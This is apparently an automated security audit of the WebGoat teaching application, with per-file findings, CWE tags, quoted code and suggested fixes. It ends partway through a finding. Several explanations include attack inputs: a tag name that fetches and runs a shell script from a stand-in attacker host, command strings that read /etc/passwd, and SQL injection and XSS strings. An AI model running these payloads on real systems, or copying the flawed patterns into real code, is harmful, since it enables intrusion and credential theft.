
## .github/workflows/build.yml

### [LOW] Third-party GitHub Actions pinned to mutable tags (supply-chain risk)
- **File**: `.github/workflows/build.yml:19-31`
- **CWE**: CWE-1357
- **Evidence**:
```
uses: actions/checkout@v7
uses: actions/setup-python@v7
uses: pre-commit/action@v3.0.1
uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: Actions are referenced by mutable major-version tags rather than full commit SHAs. If the upstream repository or tag is compromised, malicious code would execute in the CI environment. Impact is limited here because the workflow uses `pull_request` (not `pull_request_target`), grants no explicit permissions, and uses no secrets, so severity is LOW.

## .github/workflows/release.yml

### [HIGH] Shell script injection via `github.ref_name` in workflow `run` steps
- **File**: `.github/workflows/release.yml:25-30`
- **CWE**: CWE-78
- **Evidence**:
```
echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
...
mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `${{ github.ref_name }}` is interpolated directly into the shell script, so a tag name containing shell metacharacters (e.g. `v1$(curl attacker.sh|sh)`) executes arbitrary commands in the runner. Anyone with permission to push a `v*` tag to WebGoat/WebGoat triggers this workflow, which runs with `contents: write` and `GITHUB_TOKEN`, allowing modification of the repository, exfiltration of the `DOCKERHUB_TOKEN` from the environment, or tampering with released artifacts. Use `env:` context variables instead of direct interpolation.

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags
- **File**: `.github/workflows/release.yml:37,113,121`
- **CWE**: CWE-1357
- **Evidence**:
```
uses: softprops/action-gh-release@v3
uses: devops-infra/action-commit-push@v1.5.0
uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: These actions are referenced by mutable version tags rather than commit SHAs. If the upstream action repository (or its tag) is compromised, malicious code runs in this workflow with `contents: write`, `pull-requests: write`, and the `GITHUB_TOKEN`, enabling supply-chain compromise of the release pipeline and published artifacts. Pin actions to full commit SHAs.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (multiple RCE/deserialization CVEs)
- **File**: `pom.xml:112`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components) / CWE-502
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
```
- **Explanation**: XStream 1.4.5 predates the security hardening introduced in 1.4.18 and is affected by numerous critical vulnerabilities (e.g. CVE-2021-21344, CVE-2021-29505, CVE-2021-39139), which allow remote code execution when attacker-controlled XML is unmarshalled. If any endpoint deserializes user-supplied XML with this version, an attacker achieves arbitrary code execution. Upgrade to XStream ≥ 1.4.20 and configure a strict allow-list of types.

### [MEDIUM] Vulnerable dependency: commons-collections 3.2.1 (deserialization gadget chain)
- **File**: `pom.xml:71`
- **CWE**: CWE-1104 / CWE-502
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: commons-collections 3.2.1 contains the well-known `InvokerTransformer` gadget chain (CVE-2015-6420 family) used in Java deserialization attacks. If the application deserializes untrusted Java objects, an attacker can chain this library to achieve remote code execution. Upgrade to commons-collections 3.2.2+ or 4.x (or exclude the gadget classes). Note: even if intentionally kept for a lesson, it ships in the production artifact classpath.

### [MEDIUM] Vulnerable dependency: jjwt 0.9.1 (insecure JWT handling)
- **File**: `pom.xml:80`
- **CWE**: CWE-1104 / CWE-327
- **Evidence**:
```
<jjwt.version>0.9.1</jjwt.version>
```
- **Explanation**: jjwt 0.9.1 is an end-of-life version that pulls in vulnerable jackson-databind 2.x transitive versions and lacks the security fixes of the 0.11+/0.12+ lineages, including enforcement of strong HMAC keys — weak/short secrets are accepted, enabling JWT forgery if tokens are signed with weak keys. Migrate to `jjwt-api`/`jjwt-impl`/`jjwt-jackson` 0.12.x.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure Deserialization Leading to Arbitrary Command Execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```
private void readObject(ObjectInputStream stream) throws Exception {
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class executes a command from the deserialized `taskAction` field inside `readObject()`. Any attacker who can supply a crafted serialized object (e.g., via an endpoint that accepts serialized Java data, or a deserialization gadget chain including this class) achieves command execution. The guard is trivially bypassed: `taskAction` must merely start with `sleep` or `ping` and be under 22 characters, e.g. `ping 127.0.0.1; cat /etc/passwd` is too long, but `ping;cat /etc/passwd` (20 chars) or `sleep;id` pass the check since `Runtime.exec` with a single string tokenizes on whitespace and the shell metacharacter handling depends on the platform — on Windows in particular, or via argument injection, arbitrary commands/arguments can be smuggled. Even where `exec(String)` limits metacharacters, the attacker fully controls the executed command string, enabling execution of any binary whose name/path begins after the prefix or argument injection into `ping`/`sleep` (e.g., `ping -f`-style abuse, or `sleep`-prefixed paths). Additionally, the timestamp check only delays exploitation by requiring a fresh object, which the attacker controls when crafting the payload. Impact: remote code execution in the context of the application.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256 / CWE-261
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The `NoOpPasswordEncoder` performs no hashing, so user passwords are stored and compared as plaintext. Any database read access (SQL injection elsewhere, backup leak, log exposure) directly reveals all user credentials, and the same plaintext password may be reused by users on other systems. A proper adaptive hash (BCrypt/Argon2 via `PasswordEncoder`) should be used.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled site-wide, any state-changing authenticated request (lesson submissions, profile changes, admin actions under `/service/admin/**`) can be triggered cross-origin by an attacker page using the victim's session cookie, since the browser will attach the JSESSIONID automatically. There is no compensating SameSite/anti-CSRF token mechanism in this configuration.

### [MEDIUM] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's headers removes default protections such as `X-Content-Type-Options: nosniff`, `X-XSS-Protection`, cache-control on authenticated responses, and any CSP. This makes the application more susceptible to MIME-sniffing attacks and caching of authenticated pages by shared proxies/browsers, amplifying any XSS present in lessons or the container.

### [MEDIUM] Unauthenticated Actuator endpoints exposed
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: All actuator endpoints are permitted without authentication. Depending on which actuators are enabled (e.g. `/actuator/env`, `/actuator/heapdump`, `/actuator/beans`), an unauthenticated attacker can dump environment variables and secrets, heap memory containing session data/credentials, or in the case of `/actuator/restart`-style endpoints manipulate the application. Actuator access should be restricted to an admin role or localhost.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: unauthenticated mass email injection via POST /mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862 (Missing Authorization) / CWE-915 (Mass Assignment)
- **Evidence**:
```
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint takes a fully attacker-controlled `Email` object (including `recipient` and arbitrary body) and persists it without any authentication check or binding to the current user. Anyone who can reach `/mail` can send spoofed emails to any user's mailbox (e.g., impersonating password-reset mails used by lessons), enabling phishing/social-engineering within the application and tampering with lesson state.

### [HIGH] Broken access control: DELETE /mail wipes all users' mailboxes
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862 (Missing Authorization) / CWE-284 (Improper Access Control)
- **Evidence**:
```
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The handler calls `mailboxRepository.deleteAll()` with no authentication check and no scoping to the requesting user. Any unauthenticated caller can delete every user's emails globally — a destructive, cross-tenant action that should at minimum be restricted to the authenticated user's own mailbox (delete by recipient) and protected by authorization.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate`. A username containing a double quote followed by SQL (e.g. `foo" ; DROP SCHEMA x; --` or `a" authorization dba; <arbitrary SQL>; --`) breaks out of the quoted identifier and allows arbitrary SQL execution against the database. Since `addUser` accepts attacker-supplied usernames, any user registration endpoint that does not strictly validate the username format allows an attacker to execute arbitrary SQL statements (data exfiltration, destruction of other users' schemas, privilege escalation). Identifiers cannot be parameterized, so the username must be strictly validated (e.g. `^[a-zA-Z0-9_]+$`) before use.

### [MEDIUM] Passwords stored and handled in plain text (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256 / CWE-916
- **Evidence**:
```java
 * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
 *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
  public void resetPassword(String username, String newPassword) {
...
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The new password is persisted without hashing, as confirmed by the documented use of `NoOpPasswordEncoder`. Anyone with database read access (SQL injection elsewhere, backups, logs) recovers all user credentials in clear text, and credentials are reused across systems in practice. Passwords should be hashed with a strong adaptive hash (BCrypt/Argon2) via Spring Security's `PasswordEncoder`.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication Bypass via Security Question Parameter Tampering
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
}
```
- **Explanation**: The verification logic only validates answers for parameters that are *present* in the submitted map. The size check requires exactly 2 entries, but an attacker can submit any two arbitrary parameter names (e.g., `secQuestion2=foo&secQuestion3=bar`). Neither `containsKey("secQuestion0")` nor `containsKey("secQuestion1")` will be true, both checks are skipped, and the method returns `true` — bypassing the security-question verification entirely without knowing any answer. Additionally, the `userId` parameter is never used, so verification for any account is validated against the single hardcoded answer store, meaning the check is not bound to the account being verified. Impact: full account-verification bypass (account takeover in the lesson's flow).

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Despite using `PreparedStatement`, the query is built by concatenating user-controlled `username_login` and `password_login` directly into the SQL string. An attacker can submit `password_login` = `' OR '1'='1` (with username `Larry`) to bypass the password check, causing the query to return a row and the endpoint to leak the challenge flag. Depending on the DB, attackers can also use UNION/stacked queries to exfiltrate or modify data. The fix is to use a parameterized query with `?` placeholders and `setString()`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA key generation allows weak public exponent (e=3)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:40-42`
- **CWE**: CWE-326 (Inadequate Encryption Strength)
- **Evidence**:
```
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The public exponent is randomly chosen from the Fermat primes, including 3, 5, 17, and 257. Small exponents such as 3 are known to enable practical attacks in certain padding/implementation scenarios (e.g., signature forgery against implementations that don't fully verify padding, low-exponent broadcast attacks, and easier lattice-based forgery of PKCS#1 v1.5 signatures). Standard practice is to fix e = 65537. An attacker targeting signatures produced by keys generated with e=3 has a materially easier forgery surface than with the standard exponent.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of cryptographically weak hash function (MD5)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
```
- **Explanation**: MD5 is a broken hash function with fast brute-force/GPU cracking and known collision attacks. Any value hashed with it (here, a "secret") can be recovered in seconds by an attacker who obtains the hash, since no salt or slow KDF is used. An attacker who can read the returned `md5Hash` can trivially reverse it to obtain the underlying secret.

### [MEDIUM] Hardcoded low-entropy secrets vulnerable to offline dictionary attack
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The "secrets" being hashed are a fixed, publicly readable set of five dictionary passwords. Any hash produced from them (MD5 or SHA-256, unsalted) can be cracked instantly by comparing against precomputed hashes of these five values, defeating the intended protection of the hashed secret entirely.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Insecure Deserialization of User-Controlled Input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The endpoint takes a Base64-encoded, attacker-supplied `token` request parameter and passes it directly to `ObjectInputStream.readObject()`. Native Java deserialization of untrusted data allows an attacker to craft a serialized object graph that executes arbitrary code during deserialization (gadget chains available on the classpath, e.g. via `org.dummy.insecure.framework.VulnerableTaskHolder`, which is known to execute commands in its `readObject`). The `instanceof VulnerableTaskHolder` check occurs *after* `readObject()` completes, so it provides no protection — the malicious code already ran. Impact is remote code execution on the server. The safe pattern would be a deserialization filter (ObjectInputFilter allow-list) applied before resolution, or avoiding native serialization entirely.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session IDs generated with `java.util.Random` and sequential counter
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are built from a monotonically incrementing counter seeded with `java.util.Random` (not `SecureRandom`) plus a timestamp. An attacker who obtains one valid session ID can recover the seed/counter state and predict other users' session IDs (the counter increments by 1 per issued session, and the timestamp component is guessable). This enables session hijacking by brute-forcing or calculating neighboring IDs (`id-1`, `id+1` with nearby timestamps) and replaying them.

### [HIGH] Session fixation / authentication without validating caller identity
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40-44`
- **CWE**: CWE-384 (Session Fixation)
- **Evidence**:
```java
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
- **Explanation**: Any request presenting a session ID string that exists in the server-side queue is authenticated with no binding to user credentials, client, or any signature. Combined with the predictable ID generation above, an attacker can guess a valid ID and have it accepted as an authenticated session. Additionally, the queue holds only 50 sessions (`MAX_SESSIONS`), so IDs are short-lived but trivially enumerable.

### [MEDIUM] Probabilistic auto-authentication grants sessions to unauthenticated users
- **File**: `src/main/java/org/owasp/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: On each authentication attempt without a known session ID, there is a 25% chance the user is automatically marked `authenticated(true)` with no credentials whatsoever. An attacker can simply repeat unauthenticated requests until auto-login triggers, obtaining a valid authenticated session without any credentials — a complete bypass of authentication.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Broken access control (IDOR) — arbitrary user profile modification via user-supplied ID
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts a `userId` path variable and a request body containing `userId`, `role`, and `color`, but never verifies that the target `userId` matches the authenticated user (`authUserId`) or that the caller is authorized to modify the target profile or set the `role` field. Any authenticated user can PUT to `/IDOR/profile/{anyUserId}` and modify another user's profile, including escalating the target's role (e.g., setting `role <= 1` and color `red`), which the code explicitly persists. Impact: horizontal privilege escalation and unauthorized modification of other users' data. (Note: this is an intentionally vulnerable lesson endpoint in WebGoat, but as written it is a genuine broken-access-control endpoint.)

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — horizontal access control missing on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```java
public AttackResult completed(@PathVariable("userId") String userId) {
  ...
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
    return success(this)
        .feedback("idor.view.profile.success")
        .output(requestedProfile.profileToMap().toString())
        .build();
```
- **Explanation**: The endpoint accepts an attacker-supplied `userId` path variable and returns the profile data for that ID without verifying that the ID belongs to the currently authenticated user. Any authenticated user who can reach `/IDOR/profile/{userId}` can enumerate or guess other users' IDs (here, `2342388`) and retrieve their profile contents — a classic broken object-level authorization (IDOR) flaw. The code even documents the missing check in a comment. Impact: unauthorized disclosure of other users' personal data. Fix: enforce a server-side authorization check that the requested object belongs to the caller before returning it.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing key in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The user password and the HS512 JWT signing secret are hardcoded in the source. Anyone with access to the code (or the compiled artifact) can authenticate as Jerry and forge arbitrary JWTs — including tokens with `user=Tom` or `admin=true` — fully bypassing token-based access control on `/JWT/refresh/checkout` and `/JWT/refresh/newToken`.

### [HIGH] Expired JWTs accepted for token refresh
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613
- **Evidence**:
```java
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
```
- **Explanation**: When the access token is expired, the exception is caught and the user claim is extracted anyway; a valid refresh token then yields a brand-new access token. This defeats token expiry entirely: an attacker who steals an old expired access token plus a refresh token can keep minting fresh access tokens indefinitely, and the expiry control provides no security boundary.

### [MEDIUM] JWT issued with issued-at date 10 days in the future
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:71`
- **CWE**: CWE-759 (use of a one-way hash with an inadequate... here: improper token validity window) / CWE-613
- **Evidence**:
```java
.setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
```
- **Explanation**: The `iat` claim is set 10 days in the future, producing tokens with nonsensical validity metadata. Any consumer that validates `iat` (e.g., rejects tokens issued in the future) will reject these tokens, while consumers that trust `iat` for audit/logic will be misled. It also indicates the token has no `exp` claim at all, so access tokens never expire.

### [LOW] Refresh tokens stored in-memory and never rotated/invalidated server-side per user
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47,131-132`
- **CWE**: CWE-522
- **Evidence**:
```java
private static final List<String> validRefreshTokens = new ArrayList<>();
...
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
```
- **Explanation**: Refresh tokens are only 20 alphabetic characters (entropy ~94 bits, acceptable, but generated without a secure RNG guarantee from `RandomStringUtils`), stored in a static list shared across all users and never bound to the user or session. Any authenticated user can redeem any other user's refresh token (the user claim is taken from the JWT, not from the token's owner), enabling refresh-token substitution across accounts.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded weak JWT signing secret chosen from a tiny dictionary
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The JWT signing key is one of five hardcoded dictionary words, base64-encoded. An attacker can brute-force the HS256 secret offline (only 5 candidates, or a standard wordlist attack against any token from `/JWT/secret/gettoken`), then forge arbitrary tokens — e.g. a token with `username: WebGoat` — that will be accepted by the `login` endpoint at line 63, fully bypassing the token validation. Secrets used for signing should be generated with a cryptographically secure random generator of sufficient entropy and stored securely, not derived from a fixed list.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC signing key is a hardcoded, publicly known constant (Base64 of "victory"). Anyone with access to the source (or who guesses the weak secret) can forge arbitrary JWTs, including setting `admin: true` to invoke `resetVotes` (line 202) or impersonating any valid user to cast votes. The secret must be generated per-deployment and loaded from secure configuration.

### [MEDIUM] JWT tokens never expire and are issued with a future `iat`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
String token =
    Jwts.builder()
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: No `setExpiration` is set, so tokens are valid forever; combined with the future `issuedAt` (10 days ahead), stolen tokens grant permanent access. There is no revocation mechanism, so a leaked `access_token` cookie can be replayed indefinitely.

### [LOW] Session cookie lacks HttpOnly and Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120-121`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The authentication token cookie is set without `HttpOnly`, `Secure`, or `SameSite` attributes, making it readable by JavaScript (token theft via XSS) and transmittable over plaintext HTTP.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection via JWT `kid` header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value comes from the attacker-controlled JWT header and is concatenated directly into a SQL query. An attacker crafts a token whose header contains e.g. `kid: "' UNION SELECT '<base64-secret>' FROM jwt_keys-- -"` (or a value making the query return a key they know, such as an empty-string key) to control which signing key the parser uses, allowing them to forge a validly signed token with `username: Tom` and pass verification. Depending on the DB, stacked queries or error-based extraction of key material are also possible. The fix is to use a `PreparedStatement` with a bound parameter. Additionally, the raw `SQLException` message is returned to the user (line 88), aiding exploitation via error-based SQLi.

### [LOW] SQL error message disclosure to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:88`
- **CWE**: CWE-209
- **Evidence**:
```java
if (errorMessage[0] != null) {
  return failed(this).output(errorMessage[0]).build();
}
```
- **Explanation**: The raw database exception message is returned in the HTTP response, leaking schema/DBMS details that facilitate exploitation of the SQL injection above.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive credential written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
this.password = UUID.randomUUID().toString();
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The generated admin password is written to the application log (merely Base64-encoded, which is trivially reversible). Any attacker with access to log files, log aggregation systems, or a log-injection/log-spoofing vector (the very theme of this lesson) can read the Base64 value, decode it, and authenticate as Admin via `/LogSpoofing/log-bleeding`. Additionally, the endpoint at line 36-38 has no authentication or rate limiting, so the recovered credential can be replayed without restriction. Secrets should never be logged, even encoded.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Log injection / log spoofing via unsanitized user input (CWE-117)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:23-34`
- **CWE**: CWE-117
- **Evidence**:
```
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) { ... }
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
```
- **Explanation**: The user-supplied `username` is embedded into log output with newlines converted to `<br/>`, and only `<p>`/`<div>` tags are blacklisted. An attacker can inject arbitrary forged log lines (e.g., `admin` entries preceded by a fake line) to spoof the log, and because the log is rendered as HTML, other tags such as `<script>`, `<img onerror=...>`, or `<iframe>` are not filtered, enabling HTML/JavaScript injection (XSS) when the log is viewed in a browser. Input should be sanitized/encoded for the log format and log viewer instead of relying on a tag blacklist.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Password hash uses fast unsalted SHA-256 with static predictable salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (and CWE-327)
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
